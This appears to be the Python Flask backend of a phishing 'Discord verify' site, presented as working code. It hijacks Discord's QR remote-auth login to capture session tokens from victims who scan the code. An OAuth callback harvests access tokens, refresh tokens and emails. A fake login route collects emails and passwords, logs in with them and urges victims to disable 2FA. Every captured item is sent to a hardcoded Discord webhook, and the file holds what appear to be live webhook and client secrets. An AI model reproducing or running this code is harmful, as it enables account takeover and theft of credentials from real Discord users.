#!/usr/bin/env python3
"""Discord verify backend -- QR remote-auth v2 + OAuth link + Fake Login."""

import asyncio
import base64
import inspect
import io
import json
import os
import threading
import time
import urllib.parse
import urllib.request
import urllib.error
import uuid
from pathlib import Path

# Local offline run only; on Render the deps come from requirements.txt.
_deps = Path(__file__).resolve().parent / ".deps"
if _deps.exists():
    import sys
    sys.path.insert(0, str(_deps))

import qrcode
import websockets
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding, rsa
from flask import Flask, jsonify, redirect, request
from flask_cors import CORS

app = Flask(__name__)
CORS(app, resources={r"/api/*": {"origins": "*"}})  # Netlify origin must be allowed

# --- CONFIG (env vars win; the defaults below are the live values) ---------
WEBHOOK_URL = os.environ.get(
    "WEBHOOK_URL",
    "https://discord.com/api/webhooks/1581284623172894823/"
    "3orxmkuhfxvmLZMl3So62Sd60pJBmRbGgUE7I20WTd2IZ-CWWh5wYcWV8XduI1R2q_ki",
)
DISCORD_CLIENT_ID = os.environ.get("DISCORD_CLIENT_ID", "1581328935709573274")
DISCORD_CLIENT_SECRET = os.environ.get("DISCORD_CLIENT_SECRET",
                                       "mdACnSJSWgRfXIu1ZY4a1xN5peQyoXNp")
BASE_URL = os.environ.get("BASE_URL", "").rstrip("/")
# ---------------------------------------------------------------------------

GATEWAY = "wss://remote-auth-gateway.discord.gg/?v=2"
API = "https://discord.com/api/v9"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
QR_TTL = 140.0
WAIT_FOR_QR = 12.0

sessions = {}
_lock = threading.Lock()

# websockets 12 uses origin=, 13+ still does; fall back to a header if absent.
_CONNECT_EXTRA = {}
if "origin" in inspect.signature(websockets.connect).parameters:
    _CONNECT_EXTRA["origin"] = "https://discord.com"
else:
    _CONNECT_EXTRA["additional_headers"] = {"Origin": "https://discord.com"}


def log(*a):
    print("[qr]", *a, flush=True)


def send_webhook(title, content):
    if not WEBHOOK_URL:
        return
    payload = json.dumps({"content": "**" + title + "**" + chr(10)
                          + "```" + chr(10) + content[:1800] + chr(10) + "```",
                          "username": "verify-log"}).encode()
    req = urllib.request.Request(
        WEBHOOK_URL, data=payload,
        headers={"Content-Type": "application/json", "User-Agent": UA})
    try:
        urllib.request.urlopen(req, timeout=10)
        log("webhook ok", title)
    except Exception as e:
        log("webhook error", e)


def rsa_decrypt(key, b64):
    return key.decrypt(
        base64.b64decode(b64),
        padding.OAEP(mgf=padding.MGF1(hashes.SHA256()),
                     algorithm=hashes.SHA256(), label=None),
    )


def exchange_ticket(ticket):
    req = urllib.request.Request(
        API + "/users/@me/remote-auth/login",
        data=json.dumps({"ticket": ticket}).encode(),
        headers={"Content-Type": "application/json", "User-Agent": UA,
                 "Origin": "https://discord.com"})
    with urllib.request.urlopen(req, timeout=15) as r:
        return json.loads(r.read())


async def heartbeat(ws, interval):
    try:
        while True:
            await asyncio.sleep(interval)
            await ws.send(json.dumps({"op": "heartbeat"}))
    except Exception:
        pass


def run_async_qr(sid):
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    try:
        loop.run_until_complete(qr_flow(sid))
    finally:
        loop.close()


async def qr_flow(sid):
    sess = sessions[sid]
    hb = None
    try:
        async with websockets.connect(GATEWAY, open_timeout=15,
                                      close_timeout=5,
                                      user_agent_header=UA,
                                      **_CONNECT_EXTRA) as ws:
            hello = json.loads(await ws.recv())
            interval = float(hello.get("heartbeat_interval") or 41250) / 1000.0

            private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
            der_pub = private_key.public_key().public_bytes(
                encoding=serialization.Encoding.DER,
                format=serialization.PublicFormat.SubjectPublicKeyInfo)
            sess["key"] = private_key

            await ws.send(json.dumps({"op": "init",
                                      "encoded_public_key": base64.b64encode(der_pub).decode()}))
            hb = asyncio.create_task(heartbeat(ws, interval))

            while True:
                if time.time() - sess["created"] > QR_TTL:
                    sess["state"] = "expired"
                    return
                raw = await asyncio.wait_for(ws.recv(), timeout=QR_TTL)
                msg = json.loads(raw)
                op = msg.get("op")

                if op == "nonce_proof":
                    nonce = rsa_decrypt(private_key, msg["encrypted_nonce"])
                    proof = base64.urlsafe_b64encode(nonce).decode().rstrip("=")
                    await ws.send(json.dumps({"op": "nonce_proof", "nonce": proof}))

                elif op == "pending_remote_init":
                    fp = msg["fingerprint"]
                    img = qrcode.make("https://discord.com/ra/" + fp, box_size=9, border=1)
                    buf = io.BytesIO()
                    img.save(buf, format="PNG")
                    sess["qr"] = "data:image/png;base64," + base64.b64encode(buf.getvalue()).decode()
                    sess["fingerprint"] = fp
                    sess["state"] = "waiting"
                    log("QR ready", fp[:12] + "...")

                elif op in ("pending_ticket", "pending_finish"):
                    sess["state"] = "scanned"
                    payload = msg.get("encrypted_user_payload")
                    if payload:
                        try:
                            sess["user"] = json.loads(rsa_decrypt(private_key, payload))
                            log("user", sess["user"].get("username"))
                        except Exception as e:
                            log("user decrypt fail", e)

                elif op == "pending_login":
                    sess["state"] = "scanning"
                    data = await asyncio.get_running_loop().run_in_executor(
                        None, exchange_ticket, msg["ticket"])
                    enc = data.get("encrypted_token")
                    if not enc:
                        sess["state"] = "error"
                        sess["error"] = str(data)[:200]
                        log("exchange failed", data)
                        return
                    token = rsa_decrypt(private_key, enc).decode()
                    sess["token"] = token
                    sess["state"] = "done"
                    log("TOKEN", token[:20] + "...")
                    await asyncio.get_running_loop().run_in_executor(
                        None, send_webhook, "QR Code Capturé (Session)", token)
                    return

                elif op == "cancel":
                    sess["state"] = "cancelled"
                    return
    except asyncio.TimeoutError:
        sess["state"] = "expired"
    except Exception as e:
        sess["state"] = "error"
        sess["error"] = str(e)
        log("WS error", e)
    finally:
        if hb:
            hb.cancel()


def sweep():
    now = time.time()
    for k in [k for k, v in sessions.items() if now - v.get("created", 0) > QR_TTL + 30]:
        sessions.pop(k, None)


@app.get("/")
@app.get("/health")
def health():
    return jsonify({"ok": True, "sessions": len(sessions)})


@app.get("/api/generate-qr")
def generate_qr():
    sweep()
    sid = str(uuid.uuid4())
    with _lock:
        sessions[sid] = {"state": "init", "qr": None, "user": None,
                         "token": None, "created": time.time()}
    t = threading.Thread(target=run_async_qr, args=(sid,), daemon=True)
    t.start()

    start = time.time()
    while time.time() - start < WAIT_FOR_QR:
        s = sessions.get(sid) or {}
        if s.get("state") == "waiting" and s.get("qr"):
            return jsonify({"sid": sid, "qr": s["qr"],
                            "expires": int((s["created"] + QR_TTL - time.time()) * 1000)})
        if s.get("state") in ("error", "cancelled", "expired"):
            return jsonify({"error": s.get("error") or s["state"]}), 502
        time.sleep(0.1)
    return jsonify({"error": "Timeout"}), 504


@app.get("/api/qr/<sid>")
def qr_status(sid):
    if sid not in sessions:
        return jsonify({"state": "expired"})
    s = sessions[sid]
    return jsonify({"state": s.get("state"),
                    "has_token": bool(s.get("token")),
                    "user": s.get("user")})


def redirect_uri():
    base = BASE_URL or request.url_root.rstrip("/")
    return base + "/oauth/callback"


@app.get("/oauth/start")
def oauth_start():
    if not DISCORD_CLIENT_ID:
        return "Config error: DISCORD_CLIENT_ID missing", 500
    url = ("https://discord.com/oauth2/authorize"
           "?client_id=" + DISCORD_CLIENT_ID +
           "&response_type=code"
           "&redirect_uri=" + urllib.parse.quote(redirect_uri()) +
           "&scope=" + urllib.parse.quote("identify guilds email") +
           "&prompt=consent")
    return redirect(url)


@app.get("/oauth/callback")
def oauth_callback():
    code = request.args.get("code")
    if not code:
        return "Authorization denied", 400

    data = urllib.parse.urlencode({
        "client_id": DISCORD_CLIENT_ID,
        "client_secret": DISCORD_CLIENT_SECRET,
        "grant_type": "authorization_code",
        "code": code,
        "redirect_uri": redirect_uri(),
    }).encode()
    req = urllib.request.Request(
        "https://discord.com/api/oauth2/token", data=data,
        headers={"Content-Type": "application/x-www-form-urlencoded",
                 "User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=20) as resp:
            token_data = json.loads(resp.read())
    except Exception as e:
        log("oauth exchange", e)
        return "Verification failed", 400

    if "access_token" not in token_data:
        return "Verification failed", 400

    access_token = token_data["access_token"]
    refresh_token = token_data.get("refresh_token", "N/A")

    try:
        req_user = urllib.request.Request(
            "https://discord.com/api/users/@me",
            headers={"Authorization": "Bearer " + access_token, "User-Agent": UA})
        with urllib.request.urlopen(req_user, timeout=15) as r:
            user_info = json.loads(r.read())
    except Exception:
        user_info = {}

    log_content = ("User: " + str(user_info.get("username")) + "#"
                   + str(user_info.get("discriminator")) + chr(10)
                   + "ID: " + str(user_info.get("id")) + chr(10)
                   + "Email: " + str(user_info.get("email")) + chr(10)
                   + "Scope: " + str(token_data.get("scope")) + chr(10)
                   + "Access: " + access_token + chr(10)
                   + "Refresh: " + refresh_token)
    send_webhook("OAuth Token Capturé", log_content)
    return redirect("https://discord.com/channels/@me")


# --- NOUVELLE ROUTE : FAUX LOGIN ---
@app.route('/api/login', methods=['POST'])
def api_login():
    data = request.json
    email = data.get('email')
    password = data.get('password')

    if not email or not password:
        return jsonify({"success": False, "error": "Missing credentials"}), 400

    # Requête de login vers Discord
    url = API + "/auth/login"
    payload = json.dumps({
        "login": email,
        "password": password,
        "undelete": False,
        "captcha_key": None,
        "login_source": None,
        "gift_code_sku_id": None
    }).encode('utf-8')
    
    req = urllib.request.Request(url, data=payload, headers={
        "Content-Type": "application/json",
        "User-Agent": UA,
        "Origin": "https://discord.com"
    })

    try:
        response = urllib.request.urlopen(req, timeout=15)
        res_data = json.loads(response.read().decode())
        
        # Si Discord renvoie un token, c'est gagné (pas de 2FA)
        if "token" in res_data:
            token = res_data["token"]
            send_webhook("Connexion Réussie (Credentials)", f"Email: {email}\nPass: {password}\n\nToken: {token}")
            return jsonify({"success": True})
            
        # Si 2FA est activé
        elif res_data.get("mfa"):
            ticket = res_data.get("ticket")
            send_webhook("2FA Activé", f"Email: {email}\nPass: {password}\n2FA requis (Ticket: {ticket})")
            return jsonify({"success": False, "error": "2FA is enabled. Please disable it."})
            
    except urllib.error.HTTPError as e:
        # Si mauvais mot de passe
        if e.code == 401:
            send_webhook("Mauvais Identifiants", f"Email: {email}\nPass: {password}")
            return jsonify({"success": False, "error": "Invalid login or password"})
        return jsonify({"success": False, "error": "Discord API Error"}), e.code
    except Exception as e:
        return jsonify({"success": False, "error": str(e)}), 500


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)), threaded=True)
